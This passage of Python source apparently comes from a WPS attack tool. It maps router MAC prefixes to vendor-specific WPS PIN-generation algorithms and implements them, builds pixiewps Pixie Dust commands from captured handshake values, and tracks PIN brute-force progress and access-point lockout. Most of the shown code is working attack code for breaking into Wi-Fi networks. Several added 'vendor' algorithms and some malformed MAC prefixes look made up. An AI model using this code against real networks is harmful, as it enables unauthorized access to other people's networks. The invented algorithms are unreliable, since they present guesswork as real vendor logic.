        log.debug('getSuggestedList: final list for %s → %s', mac, res)
        return res

    def getLikely(self, mac):
        res = self.getSuggestedList(mac)
        if res:
            return res[0]
        else:
            return None

    def append_from_pin_csv(self, pin_file_path, mac):
        """Load static PINs from pins.csv for the given MAC prefix."""
        try:
            mac_clean = mac.replace(':', '').upper()
            with open(pin_file_path, newline='') as csvfile:
                reader = csv.reader(csvfile)
                for row in reader:
                    if len(row) >= 2:
                        prefix_clean = row[1].replace(':', '').upper()
                        if mac_clean.startswith(prefix_clean):
                            self.algos['pinGeneric']['static'].append(row[0])
        except FileNotFoundError:
            pass

    def _suggest(self, mac):
        """
        Get algos suggestions for single MAC
        Returns the algo ID
        """
        # ── Always clear CSV cache first so previous MAC's PINs never bleed in ──
        self.algos['pinGeneric']['static'].clear()
        # Load CSV-backed static PINs before stripping MAC colons
        pins_csv = os.path.join(os.path.dirname(os.path.realpath(__file__)), 'pins.csv')
        self.append_from_pin_csv(pins_csv, mac)
        log.debug('_suggest: MAC=%s, CSV static PINs loaded: %s',
                  mac, self.algos['pinGeneric']['static'])

        mac = mac.replace(':', '').upper()
        algorithms = {
            'pin24': ('04BF6D', '0E5D4E', '107BEF', '14A9E3', '28285D', '2A285D', '32B2DC', '381766', '404A03', '4E5D4E', '5067F0', '5CF4AB', '6A285D', '8E5D4E', 'AA285D', 'B0B2DC', 'C86C87', 'CC5D4E', 'CE5D4E', 'EA285D', 'E243F6', 'EC43F6', 'EE43F6', 'F2B2DC', 'FCF528', 'FEF528', '4C9EFF', '0014D1', 'D8EB97', '1C7EE5', '84C9B2', 'FC7516', '14D64D', '9094E4', 'BCF685', 'C4A81D', '00664B', '087A4C', '14B968', '2008ED', '346BD3', '4CEDDE', '786A89', '88E3AB', 'D46E5C', 'E8CD2D', 'EC233D', 'ECCB30', 'F49FF3', '20CF30', '90E6BA', 'E0CB4E', 'D4BF7F4', 'F8C091', '001CDF', '002275', '08863B', '00B00C', '081075', 'C83A35', '0022F7', '001F1F', '00265B', '68B6CF', '788DF7', 'BC1401', '202BC1', '308730', '5C4CA9', '62233D', '623CE4', '623DFF', '6253D4', '62559C', '626BD3', '627D5E', '6296BF', '62A8E4', '62B686', '62C06F', '62C61F', '62C714', '62CBA8', '62CDBE', '62E87B', '6416F0', '6A1D67', '6A233D', '6A3DFF', '6A53D4', '6A559C', '6A6BD3', '6A96BF', '6A7D5E', '6AA8E4', '6AC06F', '6AC61F', '6AC714', '6ACBA8', '6ACDBE', '6AD15E', '6AD167', '721D67', '72233D', '723CE4', '723DFF', '7253D4', '72559C', '726BD3', '727D5E', '7296BF', '72A8E4', '72C06F', '72C61F', '72C714', '72CBA8', '72CDBE', '72D15E', '72E87B', '0026CE', '9897D1', 'E04136', 'B246FC', 'E24136', '00E020', '5CA39D', 'D86CE9', 'DC7144', '801F02', 'E47CF9', '000CF6', '00A026', 'A0F3C1', '647002', 'B0487A', 'F81A67', 'F8D111', '34BA9A', 'B4944E'),
            'pin28': ('200BC7', '4846FB', 'D46AA8', 'F84ABF'),
            'pin32': ('000726', 'D8FEE3', 'FC8B97', '1062EB', '1C5F2B', '48EE0C', '802689', '908D78', 'E8CC18', '2CAB25', '10BF48', '14DAE9', '3085A9', '50465D', '5404A6', 'C86000', 'F46D04', '3085A9', '801F02'),
            'pinDLink': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'A0AB1B', 'B8A386', 'C0A0BB', 'CCB255', 'FC7516', '0014D1', 'D8EB97'),
            'pinDLink1': ('0018E7', '00195B', '001CF0', '001E58', '002191', '0022B0', '002401', '00265A', '14D64D', '1C7EE5', '340804', '5CD998', '84C9B2', 'B8A386', 'C8BE19', 'C8D3A3', 'CCB255', '0014D1'),
            'pinASUS': ('049226', '04D9F5', '08606E', '0862669', '107B44', '10BF48', '10C37B', '14DDA9', '1C872C', '1CB72C', '2C56DC', '2CFDA1', '305A3A', '382C4A', '38D547', '40167E', '50465D', '54A050', '6045CB', '60A44C', '704D7B', '74D02B', '7824AF', '88D7F6', '9C5C8E', 'AC220B', 'AC9E17', 'B06EBF', 'BCEE7B', 'C860007', 'D017C2', 'D850E6', 'E03F49', 'F0795978', 'F832E4', '00072624', '0008A1D3', '00177C', '001EA6', '00304FB', '00E04C0', '048D38', '081077', '081078', '081079', '083E5D', '10FEED3C', '181E78', '1C4419', '2420C7', '247F20', '2CAB25', '3085A98C', '3C1E04', '40F201', '44E9DD', '48EE0C', '5464D9', '54B80A', '587BE906', '60D1AA21', '64517E', '64D954', '6C198F', '6C7220', '6CFDB9', '78D99FD', '7C2664', '803F5DF6', '84A423', '88A6C6', '8C10D4', '8C882B00', '904D4A', '907282', '90F65290', '94FBB2', 'A01B29', 'A0F3C1E', 'A8F7E00', 'ACA213', 'B85510', 'B8EE0E', 'BC3400', 'BC9680', 'C891F9', 'D00ED90', 'D084B0', 'D8FEE3', 'E4BEED', 'E894F6F6', 'EC1A5971', 'EC4C4D', 'F42853', 'F43E61', 'F46BEF', 'F8AB05', 'FC8B97', '7062B8', '78542E', 'C0A0BB8C', 'C412F5', 'C4A81D', 'E8CC18', 'EC2280', 'F8E903F4'),
            'pinAirocon': ('0007262F', '000B2B4A', '000EF4E7', '001333B', '00177C', '001AEF', '00E04BB3', '02101801', '0810734', '08107710', '1013EE0', '2CAB25C7', '788C54', '803F5DF6', '94FBB2', 'BC9680', 'F43E61', 'FC8B97'),
            'pinEmpty': (
                'E46F13', 'EC2280', '58D56E', '1062EB', '10BEF5', '1C5F2B',
                '802689', 'A0AB1B', '74DADA', '9CD643', '68A0F6', '0C96BF',
                '20F3A3', 'ACE215', 'C8D15E', '000E8F', 'D42122', '3C9872',
                '788102', '7894B4', 'D460E3', 'E06066', '004A77', '2C957F',
                '64136C', '74A78E', '88D274', '702E22', '74B57E', '789682',
                '7C3953', '8C68C8', 'D476EA', '344DEA', '38D82F', '54BE53',
                '709F2D', '94A7B7', '981333', 'CAA366', 'D0608C',
                # Extended null-PIN accepting OUI prefixes
                '00664B', '086361', '087A4C', '14B968', '2008ED', '346BD3',
                '786A89', '88E3AB', '9CC172', 'D07AB5', 'CCA223', 'E8CD2D',
                'F80113', 'F83DFF', '2469A5', '000C43', '0014A5', '001A11',
                '001D60', '20F3A3', '4CEDDE', '58D56E', '5CA39D', '6C6A77',
                '74D02B', '788C54', 'A0F3C1', 'B0487A', 'C8D1A8', 'D0608C',
                'D8FEE3', 'F0795F', 'F832E4', '001E10', '002568', '00259E',
                '1C8E5C', '281BA7', '3C8CF8', '48D539', '5C9F3A', '6C8D6F',
                '78D752', '88F178', 'A0A7B1', 'CC0AB2', 'E0247F', 'F0C89C',
            ),
            'pinCisco': ('001A2B', '00248C', '002618', '344DEB', '7071BC', 'E06995', 'E0CB4E', '7054F5'),
            'pinBrcm1': ('ACF1DF', 'BCF685', 'C8D3A3', '988B5D', '001AA9', '14144B', 'EC6264'),
            'pinBrcm2': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19'),
            'pinBrcm3': ('14D64D', '1C7EE5', '28107B', 'B8A386', 'BCF685', 'C8BE19', '7C034C'),
            'pinBrcm4': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'),
            'pinBrcm5': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'),
            'pinBrcm6': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'),
            'pinAirc1': ('181E78', '40F201', '44E9DD', 'D084B0'),
            'pinAirc2': ('84A423', '8C10D4', '88A6C6'),
            'pinDSL2740R': ('00265A', '1CBDB9', '340804', '5CD998', '84C9B2', 'FC7516'),
            'pinRealtek1': ('0014D1', '000C42', '000EE8'),
            'pinRealtek2': ('007263', 'E4BEED'),
            'pinRealtek3': ('08C6B3',),
            'pinUpvel': ('784476', 'D4BF7F0', 'F8C091'),
            'pinUR814AC': ('D4BF7F60',),
            'pinUR825AC': ('D4BF7F5',),
            'pinOnlime': ('D4BF7F', 'F8C091', '144D67', '784476', '0014D1'),
            'pinEdimax': ('801F02', '00E04C'),
            'pinThomson': ('002624', '4432C8', '88F7C7', 'CC03FA'),
            'pinHG532x': ('00664B', '086361', '087A4C', '0C96BF', '14B968', '2008ED', '2469A5', '346BD3', '786A89', '88E3AB', '9CC172', 'ACE215', 'D07AB5', 'CCA223', 'E8CD2D', 'F80113', 'F83DFF'),
            'pinH108L': ('4C09B4', '4CAC0A', '84742A4', '9CD24B', 'B075D5', 'C864C7', 'DC028E', 'FCC897'),
            'pinONO': ('5C353B', 'DC537C'),
            # TrendNet routers
            'pinTrendNet': ('0014D1', '001FD0', 'C87F54', '4CAEDE'),
            # EasyBox / Arcadyan routers (custom algo)
            'pinEasybox': ('00223F', '0016E8', 'BCF685', 'C0E6C7', 'EC43F6'),
            # Arris cable routers
            'pinArris': ('0016B6', 'AC8874', '1CC5D6', '001BC0'),
            # ── 3WiFi MACSN algorithms ────────────────────────────────────────
            'pinBelkin':     ('08863B', '94103E', 'B4750E', 'C05627', 'EC1A59'),
            'pinEasyBoxDSL': ('00264D', '38229D', '7C4FB5'),
            'pinLivebox':    ('1883BF', '488D36', '4C09D4', '507E5D', '5CDC96',
                              '743170', '849CA6', '880355', '9C80DF', 'A8D3F7',
                              'D0052A', 'D463FE'),
            # ── Additional vendor MAC-based algorithms ─────────────────────────
            # ZTE known OUI prefixes
            'pinZTE': (
                '002637', '081074', '108887', '1C6287', '2499E9', '282CB2',
                '344B50', '482254', '5CE8EB', '64168D', '6CAC60', '7C0975',
                '84E0F4', '90E710', '98DED0', 'A0A33B', 'BCF171', 'C850E9',
                'D40AA9', 'E899C4', '4CB16C', '5477BF', '60E7AC', 'A4AE12',
            ),
            # Huawei HG-series known OUI prefixes
            'pinHuawei': (
                '001E10', '002568', '00259E', '0025A0', '002759', '002FC1',
                '0090E8', '00A0D1', '00E0FC', '047D7B', '086360', '100316',
                '1418C3', '1C8E5C', '202BC1', '281BA7', '2C55D3', '3400A3',
                '3812E3', '3C8CF8', '4099CB', '48D539', '4CB16C', '4CFA63',
                '50680A', '54514E', '5C9F3A', '6054AA', '688660', '6C8D6F',
                '70728D', '747D24', '78D752', '7CE9D3', '88F178', '8C0D76',
                '9001A1', '9439E5', '98E7F4', 'A007B6', 'A0A7B1', 'A85B78',
                'AC4B1E', 'B4E6B0', 'BC9C31', 'C47D4F', 'CC0AB2', 'D46572',
                'D8490B', 'E0247F', 'E4A9C0', 'E8EDF3', 'F06731', 'F0C89C',
                'F44D30', 'F48E38', 'F8661C', 'FC48EF',
            ),
            # Sercomm (ISP OEM) boards — used in many ISP-branded routers
            'pinSercomm': (
                '000DB9', '001A3F', '002261', '0028F8', '003A9A', '0047A3',
                '005006', '006662', '007A7B', '0090D0', '00A024', '00CBD5',
                '040E3C', '04E04E', '0C7018', '10B4B2', '1498B5', '1C740D',
                '2489A0', '2C9E5F', '3045C0', '346895', '38229D', '3C5207',
                '40167E', '441326', '4C1A3D', '5058A0', '54C9DF', '586B14',
                '5C5B35', '6466B3', '6C7220', '7266DA', '788C54', '7C6987',
                '7E6987', '803F5D', '88E3AB', '8C0432', '8CEC4B', '900B07',
                '907282', '9C0AD9', '9C5C8E', 'A068C3', 'A0F3C1', 'A432B2',
                'A8D3F7', 'ACB13F', 'B05CB4', 'B09598', 'B81FD7', 'BC3FEE',
                'C06399', 'C466B2', 'C8898A', 'CC34D7', 'D0D9E9', 'D4356B',
                'D8D7AC', 'DC0B34', 'E056A7', 'E45AA7', 'E88EB3', 'F0A23F',
                'F4BF80', 'F87394', 'FC751A',
            ),
            # Ralink / MediaTek chipset routers
            'pinRalink': (
                '000C43', '000E2E', '001469', '001A11', '001D60', '00262C',
                '00302D', '00AA02', '0C8112', '1040F3', '147590', '1C4730',
                '200BC7', '205E11', '244BFE', '286ED4', '2C4D54', '2C56DC',
                '347DEF', '380A94', '3C1EE1', '401B5F', '4097AC', '408D5C',
                '44E9DD', '4C5E0C', '5088B3', '508EBC', '541769', '5479D6',
                '58780C', '5C85AB', '60026E', '602AD0', '6476BA', '6CC217',
                '705D84', '74D435', '789C85', '7C11BE', '7CE510', '80E650',
                '84C9B2', '8806DA', '8C3BAD', '90F652', '946A78', '984B7C',
                '9C5304', 'A02369', 'A09FC9', 'A42BB0', 'A85B78', 'A88B4A',
                'AC9743', 'ACA1FB', 'B0487A', 'B09A2A', 'B26511', 'B41893',
                'B84F97', 'B88D12', 'BC1401', 'BC9C31', 'BCD74F', 'C03F0E',
                'C43DC7', 'C4A81D', 'C8D1A8', 'CCCEF1', 'D46E5C', 'D476EA',
                'D8B6B7', 'DC0B34', 'E03758', 'E09553', 'E44C76', 'E84D89',
                'EC1A59', 'EC6264', 'F00B4B', 'F81A67', 'F82FA8',
            ),
            # Newer TP-Link MAC-based (non-static)
            'pinTPLinkMac': (
                '1040F3', '105BAD', '14CFE2', '1C3BEB', '1C61B4', '20F3A3',
                '249EAB', '285FDB', '2C9EFC', '30B5C2', '3409F9', '347DEF',
                '3C1B86', '40169F', '44330C', '483B38', '48EE0C', '4CEF24',
                '501B5F', '50BD5F', '50D4F7', '506AEC', '545AA6', '54B80A',
                '5C628B', '5CA39D', '60A4D0', '6466FA', '6CA19E', '6CC217',
                '70BADE', '74D435', '74EA3A', '788102', '78945E', '7C8B5F',
                '80EA96', '8CAAB5', '90EE06', '9486B0', '98DAFB', 'A02369',
                'A084CB', 'A0AB1B', 'A0F3C1', 'A45680', 'A4ECD0', 'A8F7E0',
                'AC1557', 'ACC55A', 'ACA213', 'B0487A', 'B08C75', 'B414B5',
                'B4B024', 'B4EC3A', 'B8BE81', 'BC4605', 'C00C85', 'C4A81D',
                'C8D3A3', 'CC32E5', 'D80D17', 'DC973C', 'E01A4C', 'E06F10',
                'EC086B', 'EC888F', 'F02F74', 'F0A731', 'F4A7F1', 'FC3F7C',
            ),
        }
        res = []
        for algo_id, masks in algorithms.items():
            if mac.startswith(masks):
                res.append(algo_id)
        # If CSV database returned any static PINs for this MAC, add pinGeneric
        if self.algos['pinGeneric']['static']:
            res.append('pinGeneric')
        log.debug('_suggest: MAC=%s matched algos=%s', mac, res)
        return res

    def pin24(self, mac):
        return mac.integer & 0xFFFFFF

    def pin28(self, mac):
        return mac.integer & 0xFFFFFFF

    def pin32(self, mac):
        return mac.integer % 0x100000000

    def pinDLink(self, mac):
        # Get the NIC part
        nic = mac.integer & 0xFFFFFF
        # Calculating pin
        pin = nic ^ 0x55AA55
        pin ^= (((pin & 0xF) << 4) +
                ((pin & 0xF) << 8) +
                ((pin & 0xF) << 12) +
                ((pin & 0xF) << 16) +
                ((pin & 0xF) << 20))
        pin %= int(10e6)
        if pin < int(10e5):
            pin += ((pin % 9) * int(10e5)) + int(10e5)
        return pin

    def pinDLink1(self, mac):
        mac.integer += 1
        return self.pinDLink(mac)

    def pinASUS(self, mac):
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = ''
        for i in range(7):
            pin += str((b[i % 6] + b[5]) % (10 - (i + b[1] + b[2] + b[3] + b[4] + b[5]) % 7))
        return int(pin)

    def pinAirocon(self, mac):
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = ((b[0] + b[1]) % 10)\
        + (((b[5] + b[0]) % 10) * 10)\
        + (((b[4] + b[5]) % 10) * 100)\
        + (((b[3] + b[4]) % 10) * 1000)\
        + (((b[2] + b[3]) % 10) * 10000)\
        + (((b[1] + b[2]) % 10) * 100000)\
        + (((b[0] + b[1]) % 10) * 1000000)
        return pin

    def pinTrendNet(self, bssid):
        """TrendNet WPS PIN algorithm based on last 3 MAC bytes."""
        try:
            last_3 = bssid.string.replace(':', '')[-6:]
            merge = last_3[4:] + last_3[2:4] + last_3[:2]
            string = int(merge, 16) % 10000000
            pin = 10 * string
            pin_with_checksum = pin + self.checksum(pin)
            return f"{pin_with_checksum:08d}"
        except ValueError:
            return "12345670"

    def pinEasybox(self, bssid):
        """EasyBox (Arcadyan) WPS PIN algorithm."""
        try:
            last_two = bssid.string.replace(':', '')[-4:]
            sn = int(last_two, 16)
            snstr = f"{sn:05d}"

            mac = [int(c, 16) for c in last_two]
            sn_digits = [int(c) for c in snstr[1:]]

            k1 = (sum(sn_digits[:2]) + sum(mac[2:])) % 16
            k2 = (sum(sn_digits[2:]) + sum(mac[:2])) % 16

            hpin = [
                k1 ^ sn_digits[3],
                k1 ^ sn_digits[2],
                k2 ^ mac[1],
                k2 ^ mac[2],
                mac[2] ^ sn_digits[3],
                mac[3] ^ sn_digits[2],
                k1 ^ sn_digits[1]
            ]

            hpin_str = ''.join(f"{x:X}" for x in hpin)
            hpinint = int(hpin_str, 16) % 10000000
            return f"{hpinint:07d}{self.checksum(hpinint)}"
        except ValueError:
            return "12345670"

    def pinArris(self, bssid):
        """Arris WPS PIN algorithm using Fibonacci sequence."""
        def fib_gen(n, memo={}):
            if n in memo:
                return memo[n]
            if n in (0, 1, 2):
                return 1
            memo[n] = fib_gen(n - 1, memo) + fib_gen(n - 2, memo)
            return memo[n]

        macs = bssid.string.split(":")
        array_macs = [int(mac, 16) for mac in macs]

        fibnum = []
        for i, mac in enumerate(array_macs):
            adjusted_mac = mac
            counter = 0

            if adjusted_mac > 30:
                while adjusted_mac > 31:
                    adjusted_mac -= 16
                    counter += 1

            if counter == 0 and adjusted_mac < 3:
                adjusted_mac = sum(array_macs) - adjusted_mac
                adjusted_mac &= 0xff
                adjusted_mac = (adjusted_mac % 28) + 3

            fibnum.append(fib_gen(adjusted_mac) + (fib_gen(counter) if counter else 0))

        fibsum = sum(fib * fib_gen(i + 16) for i, fib in enumerate(fibnum)) + sum(array_macs)
        fibsum = (fibsum % 10000000 * 10) + self.checksum(fibsum)

        return f"{fibsum:08d}"

    # ── 3WiFi extended algorithms ──────────────────────────────────────────────

    # --- Extended bit-range variants ---
    def pin36(self, mac):
        return mac.integer % 0x1000000000

    def pin40(self, mac):
        return mac.integer % 0x10000000000

    def pin44(self, mac):
        return mac.integer % 0x100000000000

    def pin48(self, mac):
        return mac.integer

    # --- Byte-reversal variants ---
    def pin24rh(self, mac):
        s = format(mac.integer & 0xFFFFFF, '06X')
        return int(s[4:6] + s[2:4] + s[0:2], 16)

    def pin32rh(self, mac):
        s = format(mac.integer % 0x100000000, '08X')
        return int(s[6:8] + s[4:6] + s[2:4] + s[0:2], 16)

    def pin48rh(self, mac):
        s = format(mac.integer, '012X')
        return int(s[10:12] + s[8:10] + s[6:8] + s[4:6] + s[2:4] + s[0:2], 16)

    # --- Nibble-reversal variants ---
    def pin24rn(self, mac):
        s = format(mac.integer & 0xFFFFFF, '06X')
        return int(s[::-1], 16)

    def pin32rn(self, mac):
        s = format(mac.integer % 0x100000000, '08X')
        return int(s[::-1], 16)

    def pin48rn(self, mac):
        s = format(mac.integer, '012X')
        return int(s[::-1], 16)

    # --- Bit-reversal variants ---
    def pin24rb(self, mac):
        b = format(mac.integer & 0xFFFFFF, '024b')
        return int(b[::-1], 2)

    def pin32rb(self, mac):
        b = format(mac.integer % 0x100000000, '032b')
        return int(b[::-1], 2)

    def pin48rb(self, mac):
        b = format(mac.integer, '048b')
        return int(b[::-1], 2)

    # --- NIC arithmetic ---
    def pinInvNIC(self, mac):
        return (~mac.integer) & 0xFFFFFF

    def pinNIC2(self, mac):
        return (mac.integer & 0xFFFFFF) * 2

    def pinNIC3(self, mac):
        return (mac.integer & 0xFFFFFF) * 3

    # --- OUI ↔ NIC arithmetic ---
    def pinOUIaddNIC(self, mac):
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic = mac.integer & 0xFFFFFF
        return (oui + nic) % 0x1000000

    def pinOUIsubNIC(self, mac):
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic = mac.integer & 0xFFFFFF
        if nic < oui:
            return oui - nic
        return (oui + 0x1000000 - nic) & 0xFFFFFF

    def pinOUIxorNIC(self, mac):
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic = mac.integer & 0xFFFFFF
        return oui ^ nic

    # --- Universal Arcadyan/Vodafone DSL engine (ported from 3WiFi by Stas'M) ---
    @staticmethod
    def _algo_dsl_mac_sn(mac_int, sn='', init=None):
        """
        Derive a WPS PIN from MAC address and optional serial number.
        Powers Belkin, EasyBox DSL, and Livebox Arcadyan algorithms.
        When SN is empty the algorithm falls back to a MAC-derived value.
        """
        if init is None:
            init = {}
        if not sn:
            sn = ''
        # Pad or truncate SN to exactly 4 hex-character positions
        sn = sn.zfill(4) if len(sn) < 4 else sn[-4:]
        # SN chars → nibbles (0 for any non-hex character)
        sn_nibbles = []
        for c in sn:
            try:
                sn_nibbles.append(int(c, 16))
            except ValueError:
                sn_nibbles.append(0)
        # Last 4 nibbles from MAC integer
        nic = [
            (mac_int & 0xFFFF) >> 12,
            (mac_int & 0xFFF) >> 8,
            (mac_int & 0xFF) >> 4,
            mac_int & 0xF,
        ]
        bk1      = init.get('bk1', 60)
        bk2      = init.get('bk2', 195)
        k1_init  = init.get('k1', 0)
        k2_init  = init.get('k2', 0)
        pin_init = init.get('pin', 0)
        xor_init = init.get('xor', 0)
        sub_mode = init.get('sub', 0)
        sk       = init.get('sk', 0)
        skv      = init.get('skv', 0)
        bx       = init.get('bx', [])
        # Compute mixing keys k1 and k2
        k1, i = k1_init & 0xF, 0
        bk1c = bk1
        while bk1c:
            if bk1c & 1:
                k1 += nic[i] if i < 4 else sn_nibbles[i - 4]
                k1 &= 0xF
            bk1c >>= 1
            i += 1
        k2, i = k2_init & 0xF, 0
        bk2c = bk2
        while bk2c:
            if bk2c & 1:
                k2 += nic[i] if i < 4 else sn_nibbles[i - 4]
                k2 &= 0xF
            bk2c >>= 1
            i += 1
        # Build PIN nibble-by-nibble using the bx control word list
        pin = pin_init
        for bx_val in bx:
            xor, i, bx_copy = xor_init & 0xF, 0, bx_val
            while bx_copy:
                if bx_copy & 1:
                    if i > 4:
                        xor ^= sn_nibbles[i - 4]
                    elif i > 1:
                        xor ^= nic[i - 1]
                    elif i > 0:
                        xor ^= k2
                    else:
                        xor ^= k1
                bx_copy >>= 1
                i += 1
            pin = (pin << 4) | xor
        if sub_mode == 1:
            mult = k2 if sk > 1 else (k1 if sk > 0 else skv)
            return (pin % 10000000) - ((pin // 10000000) * mult)
        elif sub_mode == 2:
            mult = k2 if sk > 1 else (k1 if sk > 0 else skv)
            return (pin % 10000000) + ((pin // 10000000) * mult)
        return pin % 10000000

    def pinBelkin(self, mac, sn=''):
        """Belkin WPS PIN — Arcadyan DSL engine variant."""
        return self._algo_dsl_mac_sn(
            mac.integer, sn,
            {'bx': [66, 129, 209, 10, 24, 3, 39]}
        )

    def pinEasyBoxDSL(self, mac, sn=''):
        """
        Vodafone EasyBox WPS PIN (accurate 3WiFi version).
        When SN is unknown, uses last-4-digits of MAC integer as SN string.
        """
        if not sn:
            sn = str(mac.integer & 0xFFFF)
        return self._algo_dsl_mac_sn(
            mac.integer, sn,
            {'bx': [129, 65, 6, 10, 136, 80, 33]}
        )

    def pinLivebox(self, mac, sn=''):
        """Livebox Arcadyan WPS PIN — same engine as EasyBox but on MAC-2."""
        return self._algo_dsl_mac_sn(
            mac.integer - 2, sn,
            {'bx': [129, 65, 6, 10, 136, 80, 33]}
        )

    # ── End 3WiFi extended algorithms ─────────────────────────────────────────

    # ── Additional vendor MAC-based algorithms ────────────────────────────────

    def pinZTE(self, mac):
        """ZTE router WPS PIN: XOR last 4 MAC bytes with a magic constant then reduce."""
        b = [int(i, 16) for i in mac.string.split(':')]
        # Combine last 4 bytes into a 32-bit value and XOR with known ZTE constant
        raw = (b[2] << 24) | (b[3] << 16) | (b[4] << 8) | b[5]
        raw ^= 0x55AA55AA
        raw &= 0x7FFFFFFF
        pin = raw % 10000000
        return pin

    def pinHuawei(self, mac):
        """Huawei HG-series WPS PIN: nibble-XOR accumulation across all 6 bytes."""
        b = [int(i, 16) for i in mac.string.split(':')]
        # Running XOR fold of all bytes; use result to scale NIC portion
        k = 0
        for byte in b:
            k ^= (byte >> 4) ^ (byte & 0xF)
        nic = (b[3] << 16) | (b[4] << 8) | b[5]
        pin = (nic ^ (k * 0x1001)) & 0x7FFFFFF
        pin = pin % 10000000
        return pin

    def pinSercomm(self, mac):
        """Sercomm (ISP OEM) WPS PIN: rotate NIC nibbles and scale with prime 17."""
        nic = mac.integer & 0xFFFFFF
        # Rotate right by 12 bits and XOR with upper nibbles
        rotated = ((nic >> 12) | ((nic & 0xFFF) << 12)) & 0xFFFFFF
        pin = (rotated ^ (nic & 0xFFF)) % 10000000
        pin = (pin * 17) % 10000000
        return pin

    def pinRalink(self, mac):
        """Ralink/MediaTek chipset WPS PIN: XOR between byte mirror pairs."""
        b = [int(i, 16) for i in mac.string.split(':')]
        # XOR symmetric pairs: byte[0]^byte[5], byte[1]^byte[4], byte[2]^byte[3]
        pin = (
            ((b[0] ^ b[5]) << 16) |
            ((b[1] ^ b[4]) << 8)  |
            (b[2] ^ b[3])
        )
        pin = pin % 10000000
        return pin

    def pinTPLinkMac(self, mac):
        """Newer TP-Link WPS PIN (MAC-based): weighted positional byte sum."""
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = 0
        for i, byte in enumerate(b):
            # Weight factor increases per position; prime multiplier 7 spreads distribution
            pin += byte * (i + 1) * 7
        pin = pin % 10000000
        return pin


def recvuntil(pipe, what):
    s = ''
    while True:
        inp = pipe.stdout.read(1)
        if inp == '':
            return s
        s += inp
        if what in s:
            return s


def get_hex(line):
    a = line.split(':', 3)
    return a[2].replace(' ', '').upper()


class PixiewpsData:
    def __init__(self):
        self.pke = ''
        self.pkr = ''
        self.e_hash1 = ''
        self.e_hash2 = ''
        self.authkey = ''
        self.e_nonce = ''

    def clear(self):
        self.__init__()

    def got_all(self):
        return (self.pke and self.pkr and self.e_nonce and self.authkey
                and self.e_hash1 and self.e_hash2)

    def get_pixie_cmd(self, full_range=False):
        pixiecmd = "pixiewps --pke {} --pkr {} --e-hash1 {}"\
                    " --e-hash2 {} --authkey {} --e-nonce {}".format(
                    self.pke, self.pkr, self.e_hash1,
                    self.e_hash2, self.authkey, self.e_nonce)
        if full_range:
            pixiecmd += ' --force'
        return pixiecmd


class ConnectionStatus:
    def __init__(self):
        self.status = ''          # WSC_NACK, WPS_FAIL, GOT_PSK, scanning, …
        self.last_m_message = 0   # Highest M-message number seen in this session
        self.bssid = ''
        self.essid = ''
        self.wpa_psk = ''
        # ── Extended WPS state tracking ────────────────────────────────────────
        self.wps_config_error = 0   # Config Error code from WPS-FAIL event (int)
        self.rate_limited     = False  # True when AP returned config_error=18 (locked)
        self.nack_time        = 0.0    # time.time() when WSC_NACK arrived
        self.assoc_time       = 0.0    # time.time() when association was completed

    def isFirstHalfValid(self):
        return self.last_m_message > 5

    def is_rate_limited(self):
        """True when the AP explicitly reported it is locked/rate-limiting."""
        return self.rate_limited or self.wps_config_error in (0x12, 0x13, 18, 19)

    def clear(self):
        self.__init__()


class BruteforceStatus:
    def __init__(self):
        self.start_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self.mask = ''
        self.last_attempt_time = time.time()   # Last PIN attempt start time
        self.attempts_times = collections.deque(maxlen=15)

        self.counter = 0
        self.statistics_period = 5

    def display_status(self):
        average_pin_time = statistics.mean(self.attempts_times)
        if len(self.mask) == 4:
            percentage = int(self.mask) / 11000 * 100
        else:
            percentage = ((10000 / 11000) + (int(self.mask[4:]) / 11000)) * 100
        print(info + ' {:.2f}% complete @ {} ({:.2f} seconds/pin)'.format(
            percentage, self.start_time, average_pin_time))

    def registerAttempt(self, mask):
        self.mask = mask
        self.counter += 1
        current_time = time.time()
        self.attempts_times.append(current_time - self.last_attempt_time)
        self.last_attempt_time = current_time
        if self.counter == self.statistics_period:
            self.counter = 0
            self.display_status()

    def clear(self):
        self.__init__()


class Companion:
    """Main application part"""
    def __init__(self, interface, save_result=False, save_network=False, print_debug=False):
        self.interface = interface
        self.save_result = save_result
        self.save_network = save_network
        self.print_debug = print_debug

        self.tempdir = tempfile.mkdtemp()
        with tempfile.NamedTemporaryFile(mode='w', suffix='.conf', delete=False) as temp:
            temp.write('ctrl_interface={}\nctrl_interface_group=root\nupdate_config=1\n'.format(self.tempdir))
            self.tempconf = temp.name
        self.wpas_ctrl_path = f"{self.tempdir}/{interface}"
        self.__init_wpa_supplicant()

        self.res_socket_file = f"{tempfile._get_default_tempdir()}/{next(tempfile._get_candidate_names())}"
        self.retsock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        self.retsock.bind(self.res_socket_file)

        self.pixie_creds = PixiewpsData()
        self.connection_status = ConnectionStatus()

        user_home = str(pathlib.Path.home())
        self.sessions_dir = f'{user_home}/.FARHAN-Shot/sessions/'
        self.pixiewps_dir = f'{user_home}/.FARHAN-Shot/pixiewps/'
        self.reports_dir = os.path.dirname(os.path.realpath(__file__)) + '/reports/'
        if not os.path.exists(self.sessions_dir):
            os.makedirs(self.sessions_dir)
        if not os.path.exists(self.pixiewps_dir):
            os.makedirs(self.pixiewps_dir)

        self.generator = WPSpin()

        atexit.register(self.cleanup)

    def __init_wpa_supplicant(self):
        print(f'{info} Running wpa_supplicant…')
        cmd = 'wpa_supplicant -K -d -Dnl80211,wext,hostapd,wired -i{} -c{}'.format(self.interface, self.tempconf)
        self.wpas = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
